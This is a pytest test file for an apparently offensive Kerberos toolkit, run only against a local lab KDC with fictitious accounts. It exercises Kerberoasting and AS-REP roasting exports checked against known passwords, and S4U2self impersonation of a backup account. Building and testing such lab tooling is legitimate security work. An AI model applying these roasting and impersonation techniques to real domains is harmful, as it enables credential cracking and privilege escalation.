"""End to end tests against the in-tree lab KDC.

The lab KDC binds a loopback socket, so these tests are marked ``lab``.
"""

from __future__ import annotations

import pytest

from adap.exploit import kerberos as kb
from adap.exploit.client import KerberosClient, KerberosError
from adap.exploit.lab import LabAccount, LabKdc, LabRealm

pytestmark = pytest.mark.lab

REALM = "LAB.LOCAL"
ALICE_PASSWORD = "AlicePassw0rd!"
SVC_PASSWORD = "SvcWebPassw0rd!"
BACKUP_PASSWORD = "BackupPassw0rd!"
SPN = "http/web01.lab.local"


@pytest.fixture()
def realm() -> LabRealm:
    lab_realm = LabRealm(realm=REALM)
    lab_realm.add_account(LabAccount("alice", ALICE_PASSWORD, requires_preauth=True))
    lab_realm.add_account(
        LabAccount("svc_web", SVC_PASSWORD, spns=(SPN,), requires_preauth=True)
    )
    lab_realm.add_account(LabAccount("svc_backup", BACKUP_PASSWORD, requires_preauth=True))
    lab_realm.add_account(LabAccount("legacy", "LegacyPassw0rd!", requires_preauth=False))
    return lab_realm


@pytest.fixture()
def kdc(realm: LabRealm):
    server = LabKdc(realm).start()
    try:
        yield server
    finally:
        server.stop()


@pytest.fixture()
def client(kdc: LabKdc) -> KerberosClient:
    return KerberosClient("127.0.0.1", kdc.port)


def test_as_req_returns_a_session(client: KerberosClient) -> None:
    session = client.request_as_req("alice", ALICE_PASSWORD, REALM)
    assert session.reply.msg_type == kb.MSG_TYPE_AS_REP
    assert session.reply.crealm == REALM
    assert session.reply.client_name == "alice"
    assert len(session.session_key) in (16, 32)


def test_as_req_rejects_a_wrong_password(client: KerberosClient) -> None:
    with pytest.raises(KerberosError) as excinfo:
        client.request_as_req("alice", "WrongPassw0rd!", REALM)
    assert "PREAUTH" in str(excinfo.value).upper()


def test_as_req_rejects_an_unknown_principal(client: KerberosClient) -> None:
    with pytest.raises(KerberosError) as excinfo:
        client.request_as_req("nobody", "whatever", REALM)
    assert "PRINCIPAL_UNKNOWN" in str(excinfo.value).upper()


def test_tgs_req_returns_a_service_ticket(client: KerberosClient) -> None:
    session = client.request_as_req("alice", ALICE_PASSWORD, REALM)
    reply = client.request_tgs_req(session, SPN)
    assert reply.msg_type == kb.MSG_TYPE_TGS_REP
    assert reply.ticket.sname.components == ("http", "web01.lab.local")
    assert reply.ticket.realm == REALM


def test_tgs_req_rejects_an_unknown_service(client: KerberosClient) -> None:
    session = client.request_as_req("alice", ALICE_PASSWORD, REALM)
    with pytest.raises(KerberosError) as excinfo:
        client.request_tgs_req(session, "http/nothere.lab.local")
    assert "S_PRINCIPAL_UNKNOWN" in str(excinfo.value).upper()


def test_kerberoast_material_verifies_against_the_password(client: KerberosClient) -> None:
    session = client.request_as_req("alice", ALICE_PASSWORD, REALM)
    reply = client.request_tgs_req(session, SPN)
    export = kb.roast_export(reply, spn=SPN, service_account="svc_web")
    assert export.kind == "tgs"
    assert export.username == "svc_web"
    assert export.mode == kb.HASHCAT_MODES[export.etype]
    assert kb.verify_roast_password(export, SVC_PASSWORD, account="svc_web") is True
    assert kb.verify_roast_password(export, "WrongPassw0rd!", account="svc_web") is False


def test_asrep_material_verifies_against_the_password(client: KerberosClient) -> None:
    session = client.request_as_req("alice", ALICE_PASSWORD, REALM)
    export = kb.roast_export(session.reply, service_account="alice")
    assert export.kind == "asrep"
    assert export.username == "alice"
    assert kb.verify_roast_password(export, ALICE_PASSWORD, account="alice") is True
    assert kb.verify_roast_password(export, "WrongPassw0rd!", account="alice") is False


def test_account_without_preauth_is_roastable(client: KerberosClient) -> None:
    session = client.request_as_req("legacy", "LegacyPassw0rd!", REALM, preauth=False)
    export = kb.roast_export(session.reply, service_account="legacy")
    assert export.kind == "asrep"
    assert kb.verify_roast_password(export, "LegacyPassw0rd!", account="legacy") is True


def test_s4u2self_impersonation(client: KerberosClient) -> None:
    session = client.request_as_req("alice", ALICE_PASSWORD, REALM)
    reply = client.request_tgs_req(session, SPN, for_user=kb.Principal(kb.NAME_TYPE_PRINCIPAL, ("svc_backup",)))
    assert reply.msg_type == kb.MSG_TYPE_TGS_REP
    assert reply.ticket.realm == REALM


def test_s4u2self_rejects_an_unknown_target(client: KerberosClient) -> None:
    session = client.request_as_req("alice", ALICE_PASSWORD, REALM)
    with pytest.raises(KerberosError) as excinfo:
        client.request_tgs_req(
            session,
            SPN,
            for_user=kb.Principal(kb.NAME_TYPE_PRINCIPAL, ("ghost",)),
        )
    assert "PRINCIPAL_UNKNOWN" in str(excinfo.value).upper()


def test_s4u2self_rejects_a_tampered_checksum(client: KerberosClient) -> None:
    session = client.request_as_req("alice", ALICE_PASSWORD, REALM)
    pa_for_user = kb.encode_pa_for_user(
        kb.Principal(kb.NAME_TYPE_PRINCIPAL, ("svc_backup",)),
        REALM,
        session.session_key,
        checksum=b"\x00" * 16,
    )
    with pytest.raises(KerberosError) as excinfo:
        client.request_tgs_req(session, SPN, pa_for_user=pa_for_user)
    assert "PREAUTH" in str(excinfo.value).upper()


def test_the_kdc_logs_the_requests(kdc: LabKdc, client: KerberosClient) -> None:
    client.request_as_req("alice", ALICE_PASSWORD, REALM)
    assert any(msg_type == kb.MSG_TYPE_AS_REQ for msg_type, _, _ in kdc.request_log)
